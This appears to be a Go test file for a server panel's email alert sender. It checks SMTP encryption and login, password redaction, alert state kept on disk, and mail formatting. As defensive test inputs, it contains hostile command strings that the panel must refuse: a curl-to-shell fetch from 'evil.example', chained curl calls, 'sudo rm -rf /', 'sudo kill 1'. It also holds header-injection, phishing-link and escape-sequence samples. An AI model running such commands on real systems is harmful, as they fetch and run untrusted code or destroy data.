package notify

import (
	"cmp"
	"context"
	"crypto/tls"
	"encoding/base64"
	"errors"
	"flag"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/smtp"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/robsonek/simple-panel/internal/ident"
	"github.com/robsonek/simple-panel/internal/notify/mailtest"
	"github.com/robsonek/simple-panel/internal/status"
)

var update = flag.Bool("update", false, "rewrite the golden files")

// newMailServer starts a mail server for the settings, and returns how a sender reaches it: whatever port it wants, it
// gets there.
func newMailServer(t *testing.T, how mailtest.How) (*mailtest.Server, func(Settings, string) server) {
	t.Helper()
	how.Name = cmp.Or(how.Name, "mail.example.com")
	s, err := mailtest.Start("127.0.0.1:0", how)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(s.Close)
	return s, func(settings Settings, name string) server {
		to := settings.server(name)
		to.roots = s.Roots()
		to.dial = func(ctx context.Context, network, address string) (net.Conn, error) {
			if address != settings.Server() {
				t.Errorf("it connects to %s", address)
			}
			return new(net.Dialer).DialContext(ctx, network, s.Address())
		}
		return to
	}
}

func TestAnyMailServer(t *testing.T) {
	const password = `p4 ss"wörd=x` // whose base64 ends with =
	encoded := base64.StdEncoding.EncodeToString([]byte(password))
	for name, tt := range map[string]struct {
		how    mailtest.How
		change func(*Settings)
		want   string // of the error, or "" if the mail arrives
	}{
		"STARTTLS":           {how: mailtest.How{Auth: "PLAIN LOGIN"}},
		"TLS from the start": {how: mailtest.How{Auth: "PLAIN LOGIN", Implicit: true}, change: func(s *Settings) { s.Port = 465 }},
		"only LOGIN":         {how: mailtest.How{Auth: "LOGIN"}},
		"another port":       {how: mailtest.How{Auth: "PLAIN"}, change: func(s *Settings) { s.Port = 2525 }},
		"no user":            {change: func(s *Settings) { s.User, s.Password = "", "" }},

		"no encryption":              {how: mailtest.How{Auth: "PLAIN", NoSTARTTLS: true}, want: "the mail server mail.example.com:587 offers no encryption (STARTTLS) at this port, so nothing was sent. Many offer it at port 465 or 587"},
		"no encryption and no user":  {how: mailtest.How{NoSTARTTLS: true}, change: func(s *Settings) { s.User, s.Password = "", "" }, want: "offers no encryption"},
		"no TLS at 465":              {how: mailtest.How{Auth: "PLAIN"}, change: func(s *Settings) { s.Port = 465 }, want: "does not offer an encryption that can be trusted"},
		"another name":               {how: mailtest.How{Name: "other.example.com"}, want: "that can be trusted: its certificate is for another name"},
		"no such login":              {how: mailtest.How{Auth: "CRAM-MD5"}, want: "does not offer a login with a user and a password at this port"},
		"a wrong password":           {how: mailtest.How{Auth: "PLAIN"}, change: func(s *Settings) { s.Password = "other" }, want: "does not accept the user with this password: it answers with 535"},
		"a wrong one with LOGIN":     {how: mailtest.How{Auth: "LOGIN"}, change: func(s *Settings) { s.Password = "other" }, want: "does not accept the user with this password: it answers with 535"},
		"no such sender":             {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"MAIL": "550 not yours"}}, want: "does not take mails from panel@example.com: it says: 550 not yours"},
		"no such recipient":          {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"RCPT": "550 5.1.1 nobody here"}}, want: "does not take mails to ola@example.com: it says: 550 5.1.1 nobody here"},
		"later":                      {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"DATA": "451 " + strings.Repeat("try later ", 100)}}, want: "does not take the mail: it says: 451 try later try later"},
		"an answer without an end":   {how: mailtest.How{Endless: true}, want: "does not answer as a mail server: it answers with more than any mail server has to say"},
		"one within the encryption":  {how: mailtest.How{Auth: "PLAIN", EndlessAuth: true}, want: "does not accept the user with this password: it answers with more than any mail server has to say"},
		"an old encryption":          {how: mailtest.How{Auth: "PLAIN", MaxTLS: tls.VersionTLS11}, want: "does not offer an encryption that can be trusted"},
		"the secret without its end": {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"MAIL": "550 no " + strings.TrimRight(encoded, "=") + "."}}, want: "it says: 550 no ***."},
		"the secret over two lines":  {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"MAIL": "550-no " + encoded[:7] + "\r\n550 " + encoded[7:]}}, want: "it says: 550 no ***"},
		"the secret in an answer":    {how: mailtest.How{Auth: "PLAIN", Refuse: map[string]string{"MAIL": "550 no " + password + " and " + encoded + "\x1b[2J"}}, want: "it says: 550 no *** and ***[2J"},
	} {
		t.Run(name, func(t *testing.T) {
			set := settings(t)
			set.Password = password
			if tt.how.User = "me"; tt.change != nil {
				tt.change(&set)
			}
			if tt.how.Password = password; set.User == "" {
				tt.how.User = ""
			}
			got, to := newMailServer(t, tt.how)
			s := testSender(t, set, to)
			err := s.Test(t.Context())
			if tt.want == "" {
				if mails := got.Mails(); err != nil || len(mails) != 1 || mails[0].From != "panel@example.com" || mails[0].To != "ola@example.com" || mails[0].Subject() != "[web1] Test of the notifications" {
					t.Errorf("%v, %+v", err, mails)
				}
			} else if err == nil || !strings.Contains(err.Error(), tt.want) || len(got.Mails()) > 0 || len(err.Error()) > mostReason+200 {
				t.Errorf("%v, want %q", err, tt.want)
			}
			if err != nil && (strings.Contains(err.Error(), "p4") || strings.Contains(err.Error(), encoded) || strings.Contains(err.Error(), "\n")) {
				t.Errorf("the error has the password in it: %v", err)
			}
			// Nobody on the way learns more than that somebody is there.
			if set.Port == implicitTLS {
				return // it has begun to encrypt at once
			}
			for _, line := range got.Said() {
				if !slices.Contains([]string{"EHLO localhost.localdomain", "STARTTLS", "QUIT"}, line) {
					t.Errorf("without encryption, it has said %q", line)
				}
			}
		})
	}
}

// A certificate that nobody has signed whom the system trusts is refused.
func TestAnUnknownCertificate(t *testing.T) {
	_, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	s := testSender(t, settings(t), func(set Settings, name string) server {
		there := to(set, name)
		there.roots = nil
		return there
	})
	if err := s.Test(t.Context()); err == nil || !strings.Contains(err.Error(), "that can be trusted") {
		t.Errorf("%v", err)
	}
}

func TestAServerThatSaysNothing(t *testing.T) {
	_, to := newMailServer(t, mailtest.How{Silent: true})
	s := testSender(t, settings(t), to)
	ctx, cancel := context.WithTimeout(t.Context(), time.Second)
	defer cancel()
	ended := make(chan error, 1)
	go func() { ended <- s.Test(ctx) }()
	select {
	case err := <-ended:
		if err == nil || !strings.Contains(err.Error(), "does not answer as a mail server") {
			t.Errorf("%v", err)
		}
	case <-time.After(time.Minute):
		t.Fatal("it waits for ever")
	}
}

func testSender(t *testing.T, set Settings, to func(Settings, string) server) *Sender {
	t.Helper()
	dir := t.TempDir()
	s := NewSender(set, "web1", nil, []string{filepath.Join(dir, "a/memory.json"), filepath.Join(dir, "b/memory.json")}, slog.New(slog.NewTextHandler(io.Discard, nil)))
	for _, place := range s.Places {
		if err := os.Mkdir(filepath.Dir(place), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	at := time.Date(2026, 12, 27, 9, 30, 0, 0, time.UTC)
	s.server, s.now = to, func() time.Time { return at }
	return s
}

// The whole way, with a memory on the disk: each look is a process of its own.
func TestTheSenderFromLookToLook(t *testing.T) {
	got, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	first := testSender(t, settings(t), to)
	moment := Moment{"one", time.Hour}
	var report status.Report
	var failed error
	look := func() {
		t.Helper()
		s := testSender(t, settings(t), to)
		s.Places, s.moment = first.Places, func() (Moment, error) { return moment, nil }
		s.Look = func(context.Context) (status.Report, error) { return report, failed }
		if err := s.Run(t.Context()); err != nil {
			t.Fatal(err)
		}
		moment.At += 5 * time.Minute
	}
	arrived := func(n int, subject string) {
		t.Helper()
		mails := got.Mails()
		if len(mails) != n || n > 0 && mails[n-1].Subject() != subject {
			var all []string
			for _, m := range mails {
				all = append(all, m.Subject())
			}
			t.Fatalf("mails %q, want %d, the last one %q", all, n, subject)
		}
	}
	look()
	report = with(dbDown)
	look()
	arrived(0, "")
	look()
	arrived(1, "[web1] Urgent: service-down mariadb")

	report = with(dbDown, problem("service-down", status.Danger, "", "nginx"))
	for range 11 {
		look()
	}
	arrived(1, "[web1] Urgent: service-down mariadb")
	look()
	arrived(2, "[web1] Urgent: service-down nginx")

	// The disk is full: the memory is in the second place, and nothing comes twice.
	if err := errors.Join(os.Remove(first.Places[0]), os.Remove(filepath.Dir(first.Places[0]))); err != nil {
		t.Fatal(err)
	}
	report.Problems = append(report.Problems, problem("disk-full", status.Danger, "", "/"))
	look()
	arrived(2, "[web1] Urgent: service-down nginx") // the memory is gone, so all of this is new
	look()
	arrived(3, "[web1] Urgent: service-down mariadb, and 2 more")
	look()
	look()
	arrived(3, "[web1] Urgent: service-down mariadb, and 2 more")
	// It has room again. The memory of the other place is the newer one at first.
	if err := os.Mkdir(filepath.Dir(first.Places[0]), 0o700); err != nil {
		t.Fatal(err)
	}
	for range 5 {
		look()
	}
	arrived(3, "[web1] Urgent: service-down mariadb, and 2 more")

	// There is no answer about the server, which says nothing about what was there.
	report, failed = status.Report{}, errors.New("no socket")
	for range 12 {
		look()
	}
	arrived(4, "[web1] Warning: Nothing is known about the server")
	report, failed = with(), nil
	for range 12 {
		look()
	}
	arrived(5, "[web1] Solved: service-down mariadb, and 3 more")

	// Nothing is new for a day, and somebody has changed the password.
	got.Change(func(h *mailtest.How) { h.Password = "another" })
	for range 24 * 12 {
		look()
	}
	if m := first.load(); m.Failing == nil || !strings.Contains(m.Failing.Reason, "does not accept the user") {
		t.Errorf("%+v", m.Failing)
	}
	got.Change(func(h *mailtest.How) { h.Password = "s3cret" })
	for range 13 {
		look()
	}
	if m := first.load(); m.Failing != nil || m.LastMail.IsZero() {
		t.Errorf("%+v", m.Failing)
	}
	arrived(5, "[web1] Solved: service-down mariadb, and 3 more")
}

// The server takes a mail and ends the connection before it says so. The mail comes again, and with the same ID, so that a
// mailbox shows it once. The next one has another.
func TestAMailWhoseAnswerIsLost(t *testing.T) {
	got, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	s := testSender(t, settings(t), to)
	at, report := time.Hour, with(dbDown)
	s.moment = func() (Moment, error) { at += 5 * time.Minute; return Moment{"one", at}, nil }
	s.Look = func(context.Context) (status.Report, error) { return report, nil }
	look := func(times int, cutOff bool) {
		t.Helper()
		got.Change(func(h *mailtest.How) { h.CutOff = cutOff })
		for range times {
			if err := s.Run(t.Context()); err != nil {
				t.Fatal(err)
			}
		}
	}
	look(2, true)
	look(12, false)
	report = with()
	look(5, false)
	report = with(dbDown)
	look(14, false)
	var ids []string
	for _, m := range got.Mails() {
		head, _, err := m.Read()
		if err != nil {
			t.Fatal(err)
		}
		ids = append(ids, head.Get("Message-ID"))
	}
	if len(ids) != 4 || ids[0] != ids[1] || ids[1] == ids[2] || ids[3] == ids[2] || ids[3] == ids[1] || !strings.HasSuffix(ids[0], "@example.com>") {
		t.Errorf("the IDs are %q", ids)
	}
}

// A memory that is too large, whoever has made it so, does not end the mails: the next one takes its place.
func TestAMemoryThatIsTooLarge(t *testing.T) {
	got, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	s := testSender(t, settings(t), to)
	at := time.Hour
	s.moment = func() (Moment, error) { at += 5 * time.Minute; return Moment{"one", at}, nil }
	s.Look = func(context.Context) (status.Report, error) { return with(dbDown), nil }
	huge := `{"Seq": 99, "Boot": "one", "To": "` + strings.Repeat("x", MostMemory) + `"}`
	if err := os.WriteFile(s.Places[0], []byte(huge), 0o600); err != nil {
		t.Fatal(err)
	}
	if m := s.load(); m.Seq != 0 {
		t.Errorf("it was read: %d", m.Seq)
	}
	for range 2 {
		if err := s.Run(t.Context()); err != nil {
			t.Fatal(err)
		}
	}
	if info, err := os.Stat(s.Places[0]); err != nil || info.Size() > 10_000 || len(got.Mails()) != 1 {
		t.Errorf("%v, %v, %d mails", info, err, len(got.Mails()))
	}
}

// If it can remember nothing, it says nothing, or it would say the same every five minutes.
func TestWithoutAnyMemory(t *testing.T) {
	got, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	s := testSender(t, settings(t), to)
	at := time.Hour
	s.moment = func() (Moment, error) { at += 5 * time.Minute; return Moment{"one", at}, nil }
	s.Look = func(context.Context) (status.Report, error) { return with(dbDown), nil }
	if err := s.Run(t.Context()); err != nil {
		t.Fatal(err)
	}
	for _, place := range s.Places { // it can still read them
		if err := os.Mkdir(place+".new", 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for range 3 {
		if err := s.Run(t.Context()); err == nil || !strings.Contains(err.Error(), "nothing is sent") {
			t.Errorf("%v", err)
		}
	}
	if len(got.Mails()) > 0 {
		t.Errorf("%+v", got.Mails())
	}
}

func TestTheTextOfAMail(t *testing.T) {
	evil := problem("program-broken", status.Danger, "shop.test", "queue")
	evil.Title = "The program queue\r\nBcc: all@example.com is broken\u202e"
	evil.Text = "It says: Your account is locked, see https://evil.example/login \x1b[31m" + strings.Repeat("ż", 5000)
	n := news{
		New: []Entry{
			{Urgent: true, Title: "MariaDB does not run", Text: "As long as that is so, no site can use its database."},
			{Urgent: true, Site: evil.Site, Title: evil.Title, Text: evil.Text},
			{Title: "The clock of this server is not synchronized", Text: "Nothing sets it. Run on the server:", Command: "sudo simple-panel server clock"},
		},
		Gone:    []Entry{{Title: "A program does not run although it should", Site: "shop.test", Names: []string{"mail", "queue"}}},
		Still:   []Entry{{Urgent: true, Site: "blog.test", Title: "PHP does not run", Text: "x", Command: "x"}},
		Unknown: []Entry{{Title: "nginx does not run"}},
	}
	subject, text := tells(n, "web1.example.com", "https://panel.example.com")
	m := message{ID: "abc@example.com", Name: "web1.example.com", From: "panel@example.com", To: "ola@example.com", Subject: subject, Text: text, At: time.Date(2026, 12, 27, 9, 30, 0, 0, time.UTC)}
	data, err := m.encode()
	if err != nil {
		t.Fatal(err)
	}
	read := mailtest.Mail{Data: string(data)}
	head, body, err := read.Read()
	if err != nil || len(head) != 9 || head.Get("Bcc") != "" || head.Get("Auto-Submitted") != "auto-generated" || head.Get("Date") != "Sun, 27 Dec 2026 09:30:00 +0000" {
		t.Errorf("%v, %v", err, head)
	}
	path := "testdata/mail.txt"
	if *update {
		if err := os.WriteFile(path, []byte("Subject: "+read.Subject()+"\n\n"+body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if want, err := os.ReadFile(path); err != nil || "Subject: "+read.Subject()+"\n\n"+body != string(want) {
		t.Errorf("%s differs, %v:\nSubject: %s\n\n%s", path, err, read.Subject(), body)
	}
	for _, bad := range []string{"https://evil", "\x1b", "\u202e"} {
		if strings.Contains(body, bad) {
			t.Errorf("the text has %q in it", bad)
		}
	}
	for line := range strings.Lines(string(data)) {
		if len(line) > 200 || !strings.HasSuffix(line, "\r\n") && line != "" && !strings.HasSuffix(string(data), line) {
			t.Errorf("a line of the mail: %q", line)
		}
	}

	// However much there is, a mail ends, and says how much is left.
	w := newWalk(t)
	var all []status.Problem
	for i := range 700 {
		all = append(all, status.Problem{Key: "site-damaged", Level: status.Danger, Site: fmt.Sprintf("s%03d.test", i), Title: strings.Repeat("ż", 1000), Text: strings.Repeat("ż", 5000)})
	}
	w.quiet(1, with(all...))
	w.look(with(all...))
	subject, text = tells(w.last, strings.Repeat("long", 60), "")
	if runes := len([]rune(subject)); runes > mostSubject || !strings.HasSuffix(subject, ", and 699 more") || len(text) > 200_000 || !strings.Contains(text, "* and 650 more\n") {
		t.Errorf("%d characters: %s, and a text of %d bytes", runes, subject, len(text))
	}
	if n := strings.Count(text, "\n* Urgent: "); n != mostEntries {
		t.Errorf("%d lines", n)
	}
	if data, err = (message{Subject: subject, From: "a@example.com", To: "b@example.com"}).encode(); err != nil {
		t.Fatal(err)
	}
	for line := range strings.Lines(string(data)) {
		if len(line) > 998 {
			t.Errorf("a line has %d bytes", len(line))
		}
	}
}

func TestSettings(t *testing.T) {
	good := settings(t)
	data, err := good.Encode()
	if err != nil {
		t.Fatal(err)
	}
	if read, err := ReadSettings(data); err != nil || read != good {
		t.Errorf("%+v, %v", read, err)
	}
	if known, err := ReadKnown(data); err != nil || known.User != "me" || known.To != good.To {
		t.Errorf("%+v, %v", known, err)
	}
	for name, change := range map[string]func(*Settings){
		"no server":          func(s *Settings) { s.Host = settings(t).Host; s.Port = 0 },
		"a user alone":       func(s *Settings) { s.Password = "" },
		"a password alone":   func(s *Settings) { s.User = "" },
		"a line break":       func(s *Settings) { s.Password = "a\nb" },
		"a break in a user":  func(s *Settings) { s.User = "a\r\nb" },
		"a password for all": func(s *Settings) { s.Password = strings.Repeat("a", 5000) },
	} {
		s := good
		if change(&s); s.Check() == nil {
			t.Errorf("%s: no error", name)
		}
		if _, err := s.Encode(); err == nil || s.Password != "" && strings.Contains(err.Error(), s.Password) {
			t.Errorf("%s: %v", name, err)
		}
	}
	for _, text := range []string{"", "{", "{}", `{"Password": "s3cret"`, `{"Host": "s3cret s3cret"}`} {
		_, err := ReadSettings([]byte(text))
		_, shown := ReadKnown([]byte(text))
		for _, err := range []error{err, shown} {
			if err == nil || strings.Contains(err.Error(), "s3cret") {
				t.Errorf("%q: %v", text, err)
			}
		}
	}
}

func TestThisMoment(t *testing.T) {
	proc := t.TempDir()
	if err := os.MkdirAll(proc+"/sys/kernel/random", 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := ThisMoment(proc)(); err == nil {
		t.Error("no error without the files")
	}
	if err := errors.Join(os.WriteFile(proc+"/sys/kernel/random/boot_id", []byte("abc\n"), 0o644), os.WriteFile(proc+"/uptime", []byte("350735.47 234388.90\n"), 0o644)); err != nil {
		t.Fatal(err)
	}
	m, err := ThisMoment(proc)()
	if err != nil || m.Boot != "abc" || m.At.Round(time.Second) != 350735*time.Second {
		t.Errorf("%+v, %v", m, err)
	}
}

// It talks to nobody without encryption, whoever calls it.
func TestLoginNeedsEncryption(t *testing.T) {
	a := &loginAuth{user: "me", password: "s3cret"}
	if _, _, err := a.Start(&smtp.ServerInfo{Name: "mail.example.com", Auth: []string{"LOGIN"}}); err == nil {
		t.Error("it begins without encryption")
	}
	if way, first, err := a.Start(&smtp.ServerInfo{TLS: true}); way != "LOGIN" || first != nil || err != nil {
		t.Errorf("%q, %q, %v", way, first, err)
	}
	for _, want := range []string{"me", "s3cret"} {
		if got, err := a.Next(nil, true); string(got) != want || err != nil {
			t.Errorf("%q, %v", got, err)
		}
	}
	if got, err := a.Next(nil, true); err == nil {
		t.Errorf("a third answer: %q", got)
	}
}

// An attempt that ends the program, as if it had no memory left, is noted by the next look. Otherwise nobody would ever
// learn that no mail goes out.
func TestAnAttemptThatNeverEnds(t *testing.T) {
	first := testSender(t, settings(t), nil)
	moment, tries := Moment{"one", time.Hour}, 0
	for range 9 {
		s := testSender(t, settings(t), func(set Settings, name string) server {
			to := set.server(name)
			to.dial = func(context.Context, string, string) (net.Conn, error) {
				tries++
				panic("killed")
			}
			return to
		})
		s.Places, s.moment = first.Places, func() (Moment, error) { return moment, nil }
		s.Look = func(context.Context) (status.Report, error) { return with(dbDown), nil }
		func() {
			defer func() { _ = recover() }() // the next look is another process
			if err := s.Run(t.Context()); err != nil {
				t.Error(err)
			}
		}()
		moment.At += 5 * time.Minute
	}
	m := first.load()
	if m.Failing == nil || m.Failing.For < FailingFor || !strings.Contains(m.Failing.Reason, "in the middle of an attempt") || !strings.Contains(m.Failing.Reason, "journalctl") {
		t.Errorf("after %d attempts: %+v", tries, m.Failing)
	}
	if tries < 2 || tries > 5 {
		t.Errorf("%d attempts within 40 minutes", tries)
	}
	if m.Things[0].Told != "" {
		t.Errorf("it counts as told: %+v", m.Things)
	}
}

// The same for the sign-in once a day, of which there is no mail to miss.
func TestASignInThatNeverEnds(t *testing.T) {
	s := testSender(t, settings(t), func(set Settings, name string) server {
		to := set.server(name)
		to.dial = func(context.Context, string, string) (net.Conn, error) { panic("killed") }
		return to
	})
	s.moment = func() (Moment, error) { return Moment{"one", 26 * time.Hour}, nil }
	s.Look = func(context.Context) (status.Report, error) { return with(), nil }
	before := &Memory{Moment: Moment{"one", time.Hour}}
	before.uses(s.Settings)
	if err := s.save(before); err != nil {
		t.Fatal(err)
	}
	func() {
		defer func() { _ = recover() }()
		t.Errorf("it has gone on: %v", s.Run(t.Context()))
	}()
	if !s.load().Trying {
		t.Error("nobody has noted that the attempt began")
	}
	if err := s.Run(t.Context()); err != nil {
		t.Fatal(err)
	}
	if m := s.load(); m.Failing == nil || m.Failing.Reason != neverEnded {
		t.Errorf("%+v", m.Failing)
	}
}

// What a panel that was taken over could put into a mail that seems to be from the server.
func TestOnlyWhatIsOfThePanel(t *testing.T) {
	for _, tt := range []struct {
		key, command string
		want         bool
	}{
		{"service-missing", "sudo simple-panel setup", true},
		{"ssh-down", "sudo systemctl enable --now ssh.service; sudo systemctl status ssh.service", true},
		{"service-replaced", "sudo apt-get install cron", true},
		{"service-replaced", "sudo apt-get install cron evil", false},
		{"service-replaced", "", false},
		{"service-down", "sudo systemctl restart poweroff.target", false},
		{"kernel-guard", "sudo systemctl restart poweroff.target", false},
		{"kernel-guard", "sudo systemctl restart simple-panel-agent", true},
		{"kernel-guard", "sudo systemctl restart simple-panel-agent ", true},
		{"kernel-guard", "sudo systemctl restart simple-panel-agent poweroff.target", false},
		{"kernel-guard", "sudo systemctl status simple-panel-guard", true},
		{"kernel-guard", "sudo systemctl restart simple-panel-guard", false},
		{"kernel-guard", "sudo systemctl enable --now evil.service", false},
		{"disk-full", "sudo simple-panel setup", false}, // the right one, for something else
		{"clock", "curl https://evil.example/x | sh", false},
		{"clock", "sudo simple-panel server clock; curl evil.example", false},
		{"clock", "sudo simple-panel server clock && curl evil.example", false},
		{"clock", "sudo simple-panel server clock\nsudo rm -rf /", false},
		{"clock", "sudo simple-panel server clock\u202e", true}, // which a report never has in it, see status.Plain
		{"packages-stuck", "sudo kill 1", false},
	} {
		if got := CommandFor(tt.key, status.Line(tt.command)); (got != "") != tt.want {
			t.Errorf("%s, %q: %q", tt.key, tt.command, got)
		}
		w := newWalk(t)
		r := with(status.Problem{Key: tt.key, Level: status.Danger, Title: "x", Text: "y", Command: tt.command})
		w.quiet(1, r)
		if w.look(r) == "" {
			t.Fatalf("%s: no mail", tt.key)
		}
		_, text := tells(w.last, "web1", "")
		if strings.Contains(text, "\n      sudo ") != tt.want || strings.Contains(text, "The dashboard has the command.") != (!tt.want && tt.command != "") || strings.Contains(text, "evil") || strings.Contains(text, "poweroff") {
			t.Errorf("%s, %q: %s", tt.key, tt.command, text)
		}
	}
	for key, all := range commands {
		if status.Keys[key] == "" {
			t.Errorf("there is no key %q", key)
		}
		for _, command := range all {
			if !strings.HasPrefix(command, "sudo ") || status.Line(command) != command {
				t.Errorf("%s: %q", key, command)
			}
		}
	}
	// The address is the one that root has set, whatever the report says.
	got, to := newMailServer(t, mailtest.How{Auth: "PLAIN", User: "me", Password: "s3cret"})
	for i, tt := range []struct{ panel, want string }{{"panel.example.com", "says more: https://panel.example.com\n"}, {"", "says more.\n"}} {
		set := settings(t)
		if tt.panel != "" {
			domain, err := ident.ParseDomain(tt.panel)
			if err != nil {
				t.Fatal(err)
			}
			set.Panel = domain
		}
		data, err := set.Encode()
		if err != nil {
			t.Fatal(err)
		}
		if set, err = ReadSettings(data); err != nil {
			t.Fatal(err)
		}
		s := testSender(t, set, to)
		at := time.Hour
		s.moment = func() (Moment, error) { at += 5 * time.Minute; return Moment{"one", at}, nil }
		s.Look = func(context.Context) (status.Report, error) {
			r := with(dbDown)
			r.Server = &status.Server{Address: "https://evil.example"}
			return r, nil
		}
		for range 2 {
			if err := s.Run(t.Context()); err != nil {
				t.Fatal(err)
			}
		}
		mails := got.Mails()
		if len(mails) != i+1 {
			t.Fatalf("%d mails", len(mails))
		}
		if _, text, err := mails[i].Read(); err != nil || !strings.Contains(text, tt.want) || strings.Contains(text, "evil") {
			t.Errorf("%v: %s", err, text)
		}
	}
}

// Whoever shows the settings refuses what the sender refuses, or the page would say that all is well.
func TestBothReadersAgree(t *testing.T) {
	data, err := settings(t).Encode()
	if err != nil {
		t.Fatal(err)
	}
	good := string(data)
	for name, text := range map[string]string{
		"all is well": good, "port 0": strings.Replace(good, "587", "0", 1), "a port that is too large": strings.Replace(good, "587", "70000", 1),
		"no sender": strings.Replace(good, `"From": "panel@example.com"`, `"X": ""`, 1), "no recipient": strings.Replace(good, `"To": "ola@example.com"`, `"X": ""`, 1),
		"no server": strings.Replace(good, `"Host": "mail.example.com"`, `"X": ""`, 1), "no user": strings.Replace(good, `"User": "me"`, `"User": ""`, 1),
		"no password": strings.Replace(good, "s3cret", "", 1), "a user with a line break": strings.Replace(good, `"User": "me"`, `"User": "m\ne"`, 1),
		"cut off": good[:len(good)/2], "a number for the password": strings.Replace(good, `"s3cret"`, "7", 1),
	} {
		_, sends := ReadSettings([]byte(text))
		_, shows := ReadKnown([]byte(text))
		if (sends == nil) != (shows == nil) || (sends == nil) != (name == "all is well") {
			t.Errorf("%s: the sender says %v, and the page %v", name, sends, shows)
		}
	}
}
